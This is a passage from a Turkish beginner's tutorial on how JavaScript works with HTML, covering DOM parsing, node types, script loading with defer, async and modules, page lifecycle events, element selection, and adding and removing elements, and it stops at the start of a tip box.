---
title: JavaScript ve HTML ilişkisi
description: HTML'den DOM ağacına, betik yükleme yolları (defer, async, module), sayfa yaşam döngüsü, DOM'da öğe seçme ve değiştirme, öznitelik ile özellik farkı, olaylar ve formlar.
---

# JavaScript ve HTML ilişkisi

HTML bir sayfanın **yapısını ve içeriğini** tanımlar: "burada bir başlık, burada bir liste, burada bir düğme var" der. JavaScript ise bu yapıyı okur, değiştirir ve kullanıcının hareketlerine tepki verir. İkisinin arasında bir köprü vardır: **DOM** (**Document Object Model**, Belge Nesne Modeli). Tarayıcı HTML metnini okuyup bir nesne ağacına çevirir. JavaScript HTML metnine dokunmaz; bu ağaçla çalışır.

::: info Bu konuda
- HTML ile JavaScript'in görev paylaşımı
- Tarayıcının HTML'i okuyup DOM ağacını nasıl kurduğu; düğüm türleri
- Betiği sayfaya eklemenin yolları: klasik, `defer`, `async`, `type="module"`, içe aktarma haritası, `nomodule`, dinamik ekleme
- Sayfa yaşam döngüsü: `readyState`, `DOMContentLoaded`, `load`
- DOM'da öğe seçme; canlı ve statik koleksiyonlar
- Öğe oluşturma, ekleme, taşıma ve silme; `DocumentFragment` ve `<template>`
- `innerHTML`, `textContent`, `innerText` farkı ve XSS tehlikesi
- Öznitelik (**attribute**) ile özellik (**property**) farkı; `data-*`, `dataset`, `classList`
- Olaylar: `addEventListener` seçenekleri, yakalama ve kabarcıklanma, olay delegasyonu
- Formlar: `submit`, `FormData`, kısıt doğrulama API'si; `<noscript>` ve aşamalı geliştirme
:::

Bu sayfadaki kod örneklerini okumak için JavaScript bilmeniz gerekmiyor. Her örnekten önce ne göstereceğini, sonra da satırların ne yaptığını anlatacağız. Örnekleri denemek isterseniz herhangi bir sayfada tarayıcının geliştirici araçlarını (F12) açıp **Console** sekmesine yazabilirsiniz.

## İki dilin görev paylaşımı

HTML bir **işaretleme dilidir** (**markup language**): metnin parçalarını etiketlerle işaretleyip "bu bir başlık", "bu bir düğme" der, ama kendisi bir şey *yapmaz*. JavaScript ise bir **programlama dilidir**: bilgisayara adım adım ne yapacağını söyler.

Bu fark iki sözcükle de anlatılır:

- **Bildirimsel** (**declarative**): Ne istediğinizi söylersiniz, nasıl yapılacağını karşı tarafa bırakırsınız. HTML böyledir.
- **Buyurgan** (**imperative**): Sonuca giden adımları tek tek siz yazarsınız. JavaScript çoğunlukla böyle kullanılır.

Aynı isteği, yani "devre dışı bir düğme olsun" isteğini iki dilde karşılaştıralım. HTML'de yalnızca sonucu tarif edersiniz:

```html
<button disabled>Gönder</button>
```

JavaScript'te ise adımları yazarsınız: önce düğmeyi bulun, sonra onu devre dışı bırakın.

```js
const dugme = document.querySelector('button') // 1. Sayfadaki ilk düğmeyi bul
dugme.disabled = true                          // 2. Onu devre dışı bırak
```

| | HTML | JavaScript |
| --- | --- | --- |
| Tür | İşaretleme dili | Programlama dili |
| Yaklaşım | Bildirimsel | Çoğunlukla buyurgan |
| Görev | Yapı ve anlam (başlık, liste, form, düğme) | Davranış (tıklamaya tepki, doğrulama, veri çekme, sayfayı güncelleme) |
| Standart | HTML Living Standard (WHATWG) | ECMAScript (ECMA-262); DOM için DOM Standard (WHATWG) |
| Hata olunca | Hataları hoş görür; bozuk HTML de görüntülenir | Bir sözdizimi hatası, o betiğin tamamının çalışmasını engeller |
| Kapatılabilir mi? | Hayır, her zaman işlenir | Evet; kullanıcı JavaScript'i kapatabilir, sayfa yine okunabilir olmalıdır |

İyi bir web sayfasında HTML tek başına anlamlı ve kullanılabilir bir belgedir. JavaScript bunun üzerine etkileşim ekler. Bu yaklaşımın adı **aşamalı geliştirme**dir (**progressive enhancement**); sayfanın sonunda yeniden ele alacağız.

::: tip Akılda tutun
HTML **ne olduğunu** söyler, JavaScript **ne olacağını** söyler. JavaScript sayfayı değiştirmek istediğinde HTML metnini değil, tarayıcının ondan kurduğu DOM ağacını değiştirir.
:::

## HTML'den DOM'a: ayrıştırma

Tarayıcı sunucudan bir HTML belgesi aldığında elinde yalnızca uzun bir metin vardır. Bu metni kullanılabilir bir yapıya çevirmek için üç adım izler:

1. **Baytları karakterlere çevirme**: Ağdan gelen ham baytlar, belgenin karakter kodlamasına (**character encoding**) göre harflere çevrilir. Kodlama HTTP yanıtının başlığından ya da `<meta charset="utf-8">` öğesinden öğrenilir. Kodlama yanlış seçilirse Türkçe harfler bozuk görünür.
2. **Belirteçlere ayırma** (**tokenization**): Karakter akışı anlamlı parçalara bölünür. Bu parçalara **belirteç** (**token**) denir: belge türü bildirimi (DOCTYPE), başlangıç etiketi (`<p>`), bitiş etiketi (`</p>`), metin ve yorum.
3. **Ağacı kurma** (**tree construction**): Belirteçlerden düğümler oluşturulur ve bir ağaca yerleştirilir. Sonuç DOM ağacıdır.

Metni okuyup yapısal bir biçime çeviren bu işin genel adı **ayrıştırma**dır (**parsing**); işi yapan parçaya da **ayrıştırıcı** (**parser**) denir.

HTML ayrıştırıcısı hatalara karşı son derece hoşgörülüdür. Kapatılmamış etiketleri kapatır, unutulan `<head>` ve `<body>` öğelerini kendisi ekler. Örneğin şu iki hatalı satırı düşünün:

```html
<table><tr><td>x</td></tr></table>
<p>a<p>b
```

Tarayıcı birinci satırda tablonun içine sizin yazmadığınız bir `<tbody>` öğesi ekler. İkinci satırda ise ikinci `<p>` gelince birincinin bittiğini anlar ve iki ayrı paragraf kurar. Bu düzeltme kurallarının tamamı HTML Living Standard'da yazılıdır. Bu sayede aynı bozuk HTML her tarayıcıda aynı ağaca dönüşür.

<DomTreeDiagram />

### DOM nedir?

DOM'u bir soy ağacı gibi düşünebilirsiniz. Ağacın en tepesinde belgenin kendisi (`document`) durur. Onun altında `html` öğesi, onun altında `head` ve `body`, onların altında da sayfadaki diğer öğeler ve metinler sıralanır. Ağaçtaki her bir parçaya **düğüm** (**node**) denir. Düğümler arasında soy ağacındaki gibi ilişkiler vardır:

- **Ebeveyn** (**parent**): Bir düğümün hemen üstündeki düğüm. Şekilde `body`, `h1`'in ebeveynidir.
- **Çocuk** (**child**): Bir düğümün hemen altındaki düğümler. `h1` ve `p`, `body`'nin çocuklarıdır.
- **Kardeş** (**sibling**): Aynı ebeveyne sahip düğümler. `h1` ile `p` kardeştir.
- **Ata** (**ancestor**): Bir düğümün üstündeki bütün düğümler (ebeveyni, onun ebeveyni…).

Teknik tanımıyla DOM, belgeyi bir **düğüm ağacı** (**node tree**) olarak temsil eden ve bu ağaca erişmeyi sağlayan bir programlama arayüzüdür. Programlama arayüzü (**API**, Application Programming Interface), bir yazılımın başka kodlara sunduğu hazır komutlar ve nesneler topluluğudur. DOM, WHATWG'nin **DOM Standard** belgesinde tanımlıdır.

DOM, JavaScript dilinin (ECMAScript'in) parçası değildir. Onu tarayıcı, yani [JavaScript nedir?](./what-is-javascript) konusunda tanıdığınız **host ortamı** sağlar. Bu yüzden Node.js'te varsayılan olarak `document` diye bir nesne yoktur:

```sh
node -e "console.log(typeof document)"
# → undefined
```

### Düğüm türleri

Ağaçtaki düğümlerin hepsi aynı türden değildir. Etiketler bir türdür, etiketlerin arasındaki metinler başka bir türdür. Her düğüm türünü `nodeType` adlı özelliğindeki bir sayıyla bildirir:

| Düğüm | İngilizce | `nodeType` | Örnek |
| --- | --- | --- | --- |
| Belge | Document | 9 | `document`; ağacın kökü |
| Belge türü | DocumentType | 10 | `<!doctype html>` satırı |
| Öğe | Element | 1 | `<p>`, `<button>`, `<div>` |
| Metin | Text | 3 | Etiketlerin arasındaki metin; boşluklar ve satır sonları dahil |
| Yorum | Comment | 8 | `<!-- not -->` |
| Belge parçası | DocumentFragment | 11 | Bellekte duran, sayfaya bağlı olmayan hafif bir kap |
| Öznitelik | Attr | 2 | `class="giris"`; öğeye bağlıdır ama ağaçta onun çocuğu sayılmaz |

Aşağıdaki kod, şekildeki `<p class="giris">Selam <b>JS</b></p>` paragrafını bulur ve onun hakkında birkaç soru sorar. `//` işaretinden sonra gelen yazılar **yorumdur**; JavaScript onları çalıştırmaz, biz açıklama için yazıyoruz. `→` işareti de o satırın sonucunu gösterir.

```js
const p = document.querySelector('p') // Sayfadaki ilk <p> öğesini bul, p adıyla sakla

p.nodeType === Node.ELEMENT_NODE // → true: p bir öğe düğümüdür (1)
p.nodeName                       // → 'P': öğenin etiket adı (HTML'de büyük harfle döner)
p.firstChild.nodeType            // → 3: p'nin ilk çocuğu "Selam " metnidir, yani Text
p.attributes[0].name             // → 'class': p'nin ilk özniteliği
```

`const p = ...` satırı, bulunan öğeyi `p` adlı bir kutuya koyar; sonraki satırlar bu kutudaki öğeye `p` diye seslenir. Değişkenleri ve `const` sözcüğünü ilerleyen bölümlerde ayrıntılı göreceksiniz.

### Ağaçta gezinme

Bir düğümü bulduktan sonra ondan yola çıkıp ebeveynine, çocuklarına ya da kardeşlerine ulaşabilirsiniz. Aşağıdaki örnekte sayfada şu liste olduğunu varsayalım:

```html
<ul>
  <li>Bir</li>
  <li>İki</li>
  <li>Üç</li>
</ul>
```

```js
document.documentElement // → <html> öğesi (ağacın en üstteki öğesi)
document.head            // → <head> öğesi
document.body            // → <body> öğesi

const ul = document.querySelector('ul')

ul.parentNode            // ebeveyn düğüm (burada body)
ul.childNodes            // bütün çocuk düğümler: öğeler, metinler, yorumlar (7 tane)
ul.children              // yalnızca öğe çocuklar: üç <li> (3 tane)
ul.firstChild            // ilk çocuk düğüm: "<ul>" ile ilk "<li>" arasındaki boşluk metni!
ul.firstElementChild     // ilk öğe çocuk: <li>Bir</li>
ul.nextSibling           // sonraki kardeş düğüm (çoğu zaman yine bir boşluk metni)
ul.nextElementSibling    // sonraki kardeş öğe
```

`childNodes` neden 7, `children` neden 3 tane? Çünkü HTML'i okunaklı yazmak için kullandığınız satır sonları ve girintiler de metindir. Tarayıcı onları atmaz, birer `Text` düğümü olarak ağaca koyar. Listede üç `<li>` ve bu `<li>`'lerin önünde ve arkasında dört boşluk metni vardır: toplam yedi düğüm.

::: warning Boşluk metin düğümleri
`firstChild`, `childNodes` ve `nextSibling` çoğu zaman beklediğiniz öğeyi değil, yalnızca boşluk içeren bir metin düğümünü verir. Öğelerle çalışırken adında **Element** geçen sürümleri kullanın: `children`, `firstElementChild`, `nextElementSibling`, `parentElement`.
:::

### HTML kaynağı ile DOM aynı şey değildir

Tarayıcının "Sayfa kaynağını görüntüle" (**View Source**) komutu, sunucunun gönderdiği ham HTML metnini gösterir. Geliştirici araçlarının **Elements** paneli ise o anki DOM ağacını gösterir. İkisi zamanla birbirinden ayrılır:

- Ayrıştırıcı eksik öğeleri ekler ve hatalı iç içe geçmeleri düzeltir (yukarıdaki `<tbody>` örneği).
- JavaScript ağaca öğe ekler, siler ya da özniteliklerini değiştirir. Bu değişiklikler HTML dosyasına yansımaz, yalnızca ağacı değiştirir.
- Kullanıcının bir kutuya yazdığı değer DOM'da (`input.value`) durur; ham HTML'de görünmez.

## Betiği sayfaya eklemek

JavaScript kodu sayfaya `<script>` öğesiyle eklenir. Bir `<script>` öğesinin içindeki ya da gösterdiği koda **betik** (**script**) denir.

### Satır içi ve harici betik

Kodu iki yerde tutabilirsiniz: doğrudan HTML'in içinde ya da ayrı bir `.js` dosyasında.

```html
<!-- Satır içi (inline) betik: kod HTML'in içindedir -->
<script>
  console.log('Sayfaya gömülü kod')
</script>

<!-- Harici (external) betik: kod ayrı bir dosyadadır, src ile gösterilir -->
<script src="/js/uygulama.js"></script>
```

Harici dosyanın üç avantajı vardır: tarayıcı onu bir kez indirip **önbelleğe** (**cache**) alabilir, aynı dosya birçok sayfada kullanılabilir ve HTML sade kalır. Gerçek projelerde kod neredeyse her zaman harici dosyalarda durur.

Bunların dışında iki eski yöntem daha vardır. İkisinden de kaçının:

- **Olay işleyici öznitelikleri** (**event handler attributes**): `<button onclick="kaydet()">` gibi. Davranışı HTML'in içine karıştırır, yalnızca küresel (her yerden erişilebilen) fonksiyonları çağırabilir ve sitenin güvenlik ayarı satır içi kodu yasakladığında hiç çalışmaz. Bu güvenlik ayarının adı **İçerik Güvenliği Politikası**dır (**Content Security Policy**, CSP); [Client-Side JavaScript](./client-side-javascript) konusunda anlatılır.
- **`javascript:` adresleri**: `<a href="javascript:void(0)">` gibi. Bağlantıyı bağlantı olmaktan çıkarır, ekran okuyucu kullananların işini zorlaştırır ve CSP tarafından engellenir. Bir yere gitmeyen, yalnızca bir iş yapan şey için `<button>` kullanın.

### Yükleme stratejileri: ayrıştırıcı bir betiğe gelince ne olur?

Ayrıştırıcının HTML'i yukarıdan aşağıya okuduğunu söyledik. Yolda bir `<script>` öğesine rastlarsa ne yapacağını, öğeye yazdığınız öznitelikler belirler. Her seçeneği iki soruyla değerlendireceğiz:

1. Betik indirilirken HTML'in okunması **durur mu**?
2. Betik **ne zaman** çalışır?

#### Klasik betik (öznitelik yok)

```html
<script src="/js/uygulama.js"></script>
```

Ayrıştırıcı bu satıra gelince durur. Dosyayı indirir, çalıştırır ve ancak ondan sonra HTML'i okumaya devam eder. Bu türe **ayrıştırıcıyı engelleyen betik** (**parser-blocking script**) denir. Dosya büyükse ya da ağ yavaşsa, sayfanın geri kalanı bu süre boyunca görünmez.

Tarayıcı neden beklemek zorunda? Çünkü eski bir komut olan `document.write()`, betiğin çalıştığı yere yeni HTML yazabilir. Tarayıcı betik bitmeden sonraki HTML'in ne olacağını bilemez, bu yüzden bekler.

#### `defer`: indir ama sona sakla

```html
<script src="/js/uygulama.js" defer></script>
```

`defer` "ertele" demektir. Dosya, HTML okunmaya devam ederken arka planda indirilir. Betik ise HTML'in tamamı okunduktan **sonra** çalışır. Sayfada birden fazla `defer` betiği varsa, hangisi önce inerse insin, **HTML'deki sırayla** çalışırlar. `defer` yalnızca harici betiklerde (`src` varken) işe yarar; satır içi betiklerde yok sayılır.

#### `async`: iner inmez çalıştır

```html
<script src="https://analitik.example/a.js" async></script>
```

`async` "eşzamansız" demektir. Dosya yine arka planda indirilir, ama **indirme biter bitmez** çalışır; o kısa çalışma anında HTML'in okunması durur. Birden fazla `async` betiğin sırası garanti değildir: hangisi önce inerse o önce çalışır. Bu yüzden sayfanın geri kalanından bağımsız betikler (ziyaret istatistiği tutan analitik kodları, reklam kodları) için uygundur.

#### `type="module"`: modül olarak yükle

```html
<script type="module" src="/js/main.js"></script>
```

Bu öznitelik, betiğin bir **ES modülü** (**ECMAScript module**, ESM) olduğunu söyler. **Modül**, kendi kapsamı olan ve başka dosyalarla `import` (içe aktar) ve `export` (dışa aktar) sözcükleriyle kod paylaşan bir JavaScript dosyasıdır. Modüller birkaç bakımdan klasik betiklerden farklı davranır:

- **Kendiliğinden ertelenir.** `defer` yazmasanız da `defer` gibi davranır. Satır içi modüller de ertelenir.
- **Başka modülleri içe aktarabilir.** Tarayıcı önce `import` edilen bütün dosyaları indirir, sonra hepsini doğru sırayla çalıştırır.
- **Her zaman katı modda çalışır.** Katı mod (**strict mode**), dilin bazı hataya açık davranışlarını yasaklayan bir çalışma biçimidir. Ayrıntısı [Katı mod (Strict Mode)](../02-basic-syntax/strict-mode) konusunda anlatılır.
- **Kendi kapsamı vardır.** Modülün en dışında tanımladığınız değişkenler, bütün betiklerin ortak alanı olan küresel nesneye (`window`) eklenmez. Böylece başka betiklerle ad çakışması olmaz.
- **Bir kez çalışır.** Aynı modül sayfaya birkaç kez eklense ya da birkaç dosya tarafından içe aktarılsa bile yalnızca bir kez çalışır.
- **Kurallara bağlı yüklenir.** Başka bir siteden yükleniyorsa o sitenin izin vermesi (CORS) gerekir. Bilgisayarınızdaki bir HTML dosyasını çift tıklayıp açtığınızda (`file://` adresi) modüller çalışmaz; küçük bir yerel sunucu gerekir.
- **En dışta `await` kullanabilir.** Bu özelliğe **üst düzey `await`** (**top-level await**, ES2022) denir; `await` ilerleyen bölümlerde anlatılacak.
- `async` eklenirse (`<script type="module" async>`) modül, HTML'in bitmesini beklemeden, kendisi ve bağımlılıkları iner inmez çalışır.

#### `nomodule`: eski tarayıcılar için yedek

```html
<script type="module" src="/js/modern.js"></script>
<script nomodule src="/js/eski-tarayicilar.js"></script>
```

Modülleri tanıyan tarayıcılar `nomodule` öznitelikli betiği **çalıştırmaz**. Modülleri tanımayan çok eski tarayıcılar ise `type="module"` satırını anlamaz ve yalnızca `nomodule` betiğini çalıştırır. Böylece her tarayıcı kendine uygun dosyayı alırdı. Bugün bütün güncel tarayıcılar modülleri desteklediğinden yeni projelerde bu kalıba gerek yoktur.

<ScriptLoadingDiagram />

| Yöntem | İndirirken HTML'in okunması durur mu? | Ne zaman çalışır? | Sıra korunur mu? | Satır içi betikte işe yarar mı? |
| --- | --- | --- | --- | --- |
| Klasik `<script>` | Evet | İner inmez | Evet | Anlamsız; satır içi betik zaten hemen çalışır |
| `<script defer>` | Hayır | HTML okunduktan sonra, `DOMContentLoaded` olayından önce | Evet | Hayır, yok sayılır |
| `<script async>` | Hayır (yalnızca çalışırken durur) | İner inmez | Hayır | Hayır, yok sayılır |
| `<script type="module">` | Hayır | HTML okunduktan sonra (ertelenmiş) | Evet | Evet, satır içi modül de ertelenir |
| `<script type="module" async>` | Hayır (yalnızca çalışırken durur) | Modül ve bağımlılıkları inince | Hayır | Evet |
| JavaScript ile eklenen betik | Hayır | İner inmez (varsayılan olarak `async` gibi) | Hayır (`async = false` yapılırsa evet) | — |

Sayfanın kendi kodu için önerilen düzen şudur:

```html
<head>
  <!-- Önerilen: head içinde, defer ya da type="module" ile -->
  <script src="/js/uygulama.js" defer></script>
  <script type="module" src="/js/main.js"></script>

  <!-- Sayfadan bağımsız, sırası önemsiz betik -->
  <script src="https://analitik.example/a.js" async></script>
</head>
```

Betikleri `<head>` içine koymak, tarayıcının onları sayfanın en başında fark edip indirmeye başlamasını sağlar. `defer` ve `type="module"` de çalışmayı HTML okunana kadar ertelediği için sayfanın görünmesi gecikmez.

::: warning Head içindeki klasik betik, sayfadaki öğeyi bulamaz
Aşağıdaki betik `<head>` içinde ve `defer` olmadan yazılmıştır. Ayrıştırıcı ona geldiğinde `<body>` daha okunmamıştır, yani düğme henüz ağaçta yoktur.

```html
<head>
  <script>
    document.querySelector('#btn').addEventListener('click', kaydet)
    // TypeError: Cannot read properties of null (reading 'addEventListener')
  </script>
</head>
<body>
  <button id="btn">Kaydet</button>
</body>
```

Satırı adım adım okuyalım. `document.querySelector('#btn')` düğmeyi arar, bulamaz ve "hiçbir şey" anlamına gelen `null` değerini döndürür. Ardından `null.addEventListener(...)` çalışır. `null`'ın hiçbir özelliği olmadığı için JavaScript `TypeError` hatası verir ve betik orada durur.

Çözüm: Betiği `defer` ya da `type="module"` ile yükleyin; ikisi de HTML'in tamamı okunana kadar bekler. Eski yöntem, betiği `</body>` etiketinin hemen önüne koymaktı. Bu da çalışır, ama tarayıcı dosyayı daha geç fark ettiği için indirme de geç başlayabilir.
:::

Betiklerin hangi sırayla çalıştığını [Çalışma sırası (Execution Order)](../02-basic-syntax/execution-order) konusunda daha ayrıntılı göreceksiniz.

### İçe aktarma haritası (import map)

Bir modül başka bir modülü normalde dosya yoluyla içe aktarır: `import { tarihBicimle } from '/js/yardimci.js'`. Kodda yalnızca kısa bir ad (`'yardimci'`) yazmak isterseniz, tarayıcıya bu adın hangi dosyaya karşılık geldiğini söylemeniz gerekir. **İçe aktarma haritası** (**import map**) tam olarak bunu yapar:

```html
<!-- 1. Harita: 'yardimci' adını bir dosya yoluna eşler -->
<script type="importmap">
  {
    "imports": {
      "yardimci": "/js/yardimci.js"
    }
  }
</script>

<!-- 2. Modül: kısa adı kullanır, tarayıcı haritaya bakıp doğru dosyayı yükler -->
<script type="module">
  import { tarihBicimle } from 'yardimci'
  console.log(tarihBicimle(new Date()))
</script>
```

Yol içermeyen `'yardimci'` gibi kısa modül adlarına **çıplak belirteç** (**bare specifier**) denir. Harita olmadan tarayıcı çıplak belirteci tanımaz ve hata verir. Harita, modüllerden önce yazılmalıdır.

### Betiği JavaScript ile eklemek

Bazen bir betiği ancak gerektiğinde, örneğin kullanıcı haritayı açmak istediğinde yüklemek istersiniz. Bunun için JavaScript ile yeni bir `<script>` öğesi oluşturup sayfaya ekleyebilirsiniz:

```js
const s = document.createElement('script') // Yeni, boş bir <script> öğesi oluştur
s.src = '/js/harita.js'                     // Hangi dosyayı yükleyeceğini söyle
s.async = false                             // Sırayı koru (varsayılan olarak async davranır)
s.onload = () => console.log('harita.js yüklendi')      // Başarılı yüklenince çalışacak kod
s.onerror = () => console.error('harita.js yüklenemedi') // Yüklenemezse çalışacak kod
document.head.append(s)                     // Öğeyi head'e ekle: indirme şimdi başlar
```

Öğe sayfaya eklendiği anda tarayıcı dosyayı indirmeye başlar. `() => ...` biçimindeki yazımlar küçük birer fonksiyondur ve "yükleme bitince bunu yap" demenin yoludur. Bu yazıma **ok fonksiyonu** (**arrow function**) denir; fonksiyonlar ilerleyen bölümlerde ayrıntılı anlatılacak.

Modern kodda aynı işi **dinamik içe aktarma** (**dynamic import**, ES2020) daha kısa yoldan yapar:

```js
const { haritayiCiz } = await import('/js/harita.js') // Modülü şimdi yükle, haritayiCiz'i al
haritayiCiz()                                          // ve çalıştır
```

`import()` bir modülü kodun herhangi bir yerinde, tam ihtiyaç duyulduğu anda yükler. Yükleme zaman aldığı için sonucu hemen değil, bir **söz** (**Promise**) olarak döndürür; `await` sözcüğü bu sözün yerine gelmesini bekler. Promise ve `await` ilerleyen bölümlerde ayrıntılı anlatılacak.

::: tip Ön yükleme ipuçları
Tarayıcıya bir dosyanın yakında gerekeceğini önceden söyleyebilirsiniz. Klasik betik için `<link rel="preload" href="/js/a.js" as="script">`, modül için `<link rel="modulepreload" href="/js/main.js">` yazılır. Bu satırlar indirmeyi erken başlatır; dosyanın ne zaman çalışacağını yine `<script>` öğesinin kuralları belirler.
:::

::: warning document.write kullanmayın
`document.write()` sayfa okunurken belgeye HTML yazar ve ayrıştırıcıyı bekletir. Sayfa yüklendikten sonra çağrılırsa daha da kötüsü olur: belgenin **tamamını siler** ve yerine yalnızca yazdığınız metni koyar. Chrome, yavaş bağlantılarda `document.write` ile eklenen başka sitelerin betiklerini engelleyebilir. Sayfaya içerik eklemek için bu sayfada anlatılan DOM yöntemlerini kullanın.
:::

## Sayfa yaşam döngüsü

Bir sayfa açılırken belirli aşamalardan geçer. JavaScript bu aşamaları iki yoldan izleyebilir: `document.readyState` özelliğini okuyarak ve aşama değiştiğinde tarayıcının gönderdiği **olayları** (**events**) dinleyerek. Olay, "şu an şu oldu" diye yapılan bir bildirimdir; ayrıntısını aşağıda "Olaylar" başlığında göreceksiniz.

| `readyState` | Anlamı | Bu aşamada ne olur? |
| --- | --- | --- |
| `loading` | HTML hala okunuyor | Klasik betikler karşılaşıldıkları yerde çalışır |
| `interactive` | HTML'in tamamı okundu, DOM ağacı hazır | Önce `defer` ve modül betikleri sırayla çalışır, ardından `DOMContentLoaded` olayı gelir |
| `complete` | Görseller, stil dosyaları ve iframe'ler dahil her şey yüklendi | Ardından `window` üzerinde `load` olayı gelir |

En sık kullanılan olaylar şunlardır:

- **`DOMContentLoaded`** (`document` üzerinde): DOM ağacı tamamen kurulmuş ve ertelenmiş betikler çalışmıştır. Görsellerin ve `async` betiklerin yüklenmesini beklemez. DOM ile çalışmaya başlamak için doğru andır.
- **`load`** (`window` üzerinde): Sayfanın bütün kaynakları, görseller dahil yüklenmiştir. Örneğin bir görselin gerçek boyutunu öğrenmek istiyorsanız bu olayı beklersiniz.
- **`pagehide`** ve **`visibilitychange`**: Kullanıcı sayfadan ayrılırken ya da sekmeyi arka plana atarken gelir. Son verileri kaydetmek için bunları kullanın. Eskiden kullanılan `unload` olayı her durumda gelmez ve tarayıcılar onu kullanımdan kaldırmaktadır.
- **`beforeunload`**: Kullanıcı sayfadan ayrılmak üzereyken gelir. Kaydedilmemiş bir değişiklik varsa tarayıcının "Sayfadan ayrılmak istediğinize emin misiniz?" sorusunu göstermesini sağlamak için kullanılır.

Aşağıdaki betik `<head>` içinde, klasik betik olarak durur. Önce o anki aşamayı yazdırır, sonra her aşama değişikliğinde konsola bir satır yazacak dinleyiciler kurar:

```js
console.log(document.readyState) // → 'loading': HTML henüz okunuyor

// Her aşama değişikliğinde çalışır
document.addEventListener('readystatechange', () => {
  console.log('readyState:', document.readyState)
})

// DOM hazır olunca bir kez çalışır
document.addEventListener('DOMContentLoaded', () => {
  console.log('DOM hazır')
})

// Her şey yüklenince bir kez çalışır
window.addEventListener('load', () => {
  console.log('Her şey yüklendi')
})

// Konsoldaki sıra:
// → loading
// → readyState: interactive
// → DOM hazır
// → readyState: complete
// → Her şey yüklendi
```

`addEventListener` satırları kodu hemen çalıştırmaz; "bu olay olduğunda şu fonksiyonu çağır" diye bir kayıt bırakır. Bu yüzden ilk satır hemen yazılır, diğerleri sırası geldikçe gelir.

::: tip Stil dosyaları da betiği bekletebilir
CSS dosyaları, sayfanın ekrana çizilmesini yüklenene kadar bekletir (**render-blocking**). Ayrıca bir stil dosyasından sonra gelen klasik betik, o stil dosyası yüklenene kadar çalışmaz; çünkü betik, öğelerin stilini sorabilir ve doğru cevap için stilin hazır olması gerekir. Bu ayrıntı [JavaScript ve CSS ilişkisi](./javascript-and-css) konusunda anlatılır.
:::

## DOM'da öğe seçme

Bir öğeyle çalışmak için önce onu bulmanız gerekir. En esnek yol, CSS'ten tanıdığınız **seçicileri** (**selectors**) kullanmaktır. Seçici, hangi öğeleri istediğinizi tarif eden kısa bir ifadedir:

- `li`: bütün `<li>` öğeleri
- `.kart`: `class="kart"` olan öğeler
- `#sepet`: `id="sepet"` olan öğe
- `.kart > h2`: `kart` sınıflı bir öğenin hemen içindeki `<h2>` öğeleri

| Yöntem | Ne döndürür? | Canlı mı? | Not |
| --- | --- | --- | --- |
| `getElementById('id')` | Tek öğe ya da `null` | — | Kimliğe (`id`) göre arar; yalnızca `document` üzerinde vardır |
| `getElementsByClassName('a')` | `HTMLCollection` | Evet | Sınıf adına göre |
| `getElementsByTagName('li')` | `HTMLCollection` | Evet | Etiket adına göre |
| `querySelector('seçici')` | İlk eşleşen öğe ya da `null` | — | Her CSS seçicisini kabul eder |
| `querySelectorAll('seçici')` | `NodeList` | Hayır (statik) | Eşleşen bütün öğeler; `forEach` ile dolaşılabilir |
| `el.closest('seçici')` | Seçiciye uyan en yakın ata (öğenin kendisi dahil) ya da `null` | — | Olay delegasyonunda çok kullanılır |
| `el.matches('seçici')` | `true` ya da `false` | — | "Bu öğe seçiciye uyuyor mu?" sorusunun cevabı |

Birden çok öğe döndüren yöntemler bir **koleksiyon** (**collection**), yani öğe listesi verir. Bu listeler iki türlüdür:

- **Canlı koleksiyon** (**live collection**): DOM değiştikçe kendiliğinden güncellenir. `getElementsBy...` yöntemleri böyle liste döndürür.
- **Statik koleksiyon** (**static collection**): Seçildiği anın fotoğrafıdır; sonradan değişmez. `querySelectorAll` böyle liste döndürür.

Farkı görmek için üç `<li>` içeren bir listeyle iki koleksiyon alalım, sonra listeye dördüncü bir `<li>` ekleyelim:

```js
const canli = document.getElementsByTagName('li') // canlı liste
const statik = document.querySelectorAll('li')    // statik liste

console.log(canli.length, statik.length) // → 3 3

document.querySelector('ul').append(document.createElement('li')) // dördüncü <li>'yi ekle

console.log(canli.length, statik.length) // → 4 3
```

Ekleme sonrasında canlı liste yeni öğeyi kendiliğinden gördü ve 4 oldu. Statik liste ise ilk seçimdeki 3 öğeyi tutmaya devam etti.

::: warning Canlı koleksiyonu dolaşırken değiştirmek
Canlı bir koleksiyonu baştan sona dolaşırken öğe silerseniz liste her silmede küçülür, sıra numaraları kayar ve bazı öğeler atlanır. Önce sabit bir diziye çevirin, sonra dolaşın: `Array.from(koleksiyon)` ya da `[...koleksiyon]`.
:::

## Öğe oluşturma, ekleme ve silme

JavaScript ile sayfaya yeni öğe eklemek iki adımdır: önce öğeyi **oluşturursunuz** (henüz sayfada değildir), sonra onu ağaçta bir yere **yerleştirirsiniz**. Aşağıdaki örnek tek maddelik bir alışveriş listesiyle başlar ve her satırdan sonra listenin son halini yorumda gösterir:

```html
<ul id="liste">
  <li>Süt</li>
</ul>
```

```js
const liste = document.querySelector('#liste')

const ekmek = document.createElement('li') // Yeni bir <li> oluştur (henüz sayfada değil)
ekmek.textContent = 'Ekmek'                // İçine metin yaz
liste.append(ekmek)                        // Listenin SONUNA ekle → Süt, Ekmek

const yumurta = document.createElement('li')
yumurta.textContent = 'Yumurta'
liste.prepend(yumurta)                     // Listenin BAŞINA ekle → Yumurta, Süt, Ekmek

const peynir = document.createElement('li')
peynir.textContent = 'Peynir'
ekmek.before(peynir)                       // Ekmek'in hemen ÖNÜNE koy → Yumurta, Süt, Peynir, Ekmek

const zeytin = document.createElement('li')
zeytin.textContent = 'Zeytin'
ekmek.replaceWith(zeytin)                  // Ekmek'in YERİNE koy → Yumurta, Süt, Peynir, Zeytin

yumurta.remove()                           // Yumurta'yı SİL → Süt, Peynir, Zeytin
```

Bu yöntemlerin özeti:

- `ebeveyn.append(x)` ve `ebeveyn.prepend(x)`: `x`'i ebeveynin içine, sona ya da başa ekler.
- `oge.before(x)` ve `oge.after(x)`: `x`'i öğenin hemen önüne ya da arkasına, kardeş olarak ekler.
- `oge.replaceWith(x)`: Öğeyi çıkarıp yerine `x`'i koyar.
- `oge.remove()`: Öğeyi ağaçtan siler.
- `oge.cloneNode(true)`: Öğenin içindekilerle birlikte bir kopyasını üretir (`true` "derin kopya" demektir).

Bu yöntemler birden çok değer alabilir ve düz metni de kabul eder: `liste.append('not: ', yeniOge)`. Eski kodlarda aynı işleri yapan `appendChild`, `insertBefore`, `removeChild` ve `replaceChild` yöntemlerini görürsünüz; hala çalışırlar ama yenileri daha kullanışlıdır.

::: tip Sayfadaki bir öğeyi eklemek onu taşır
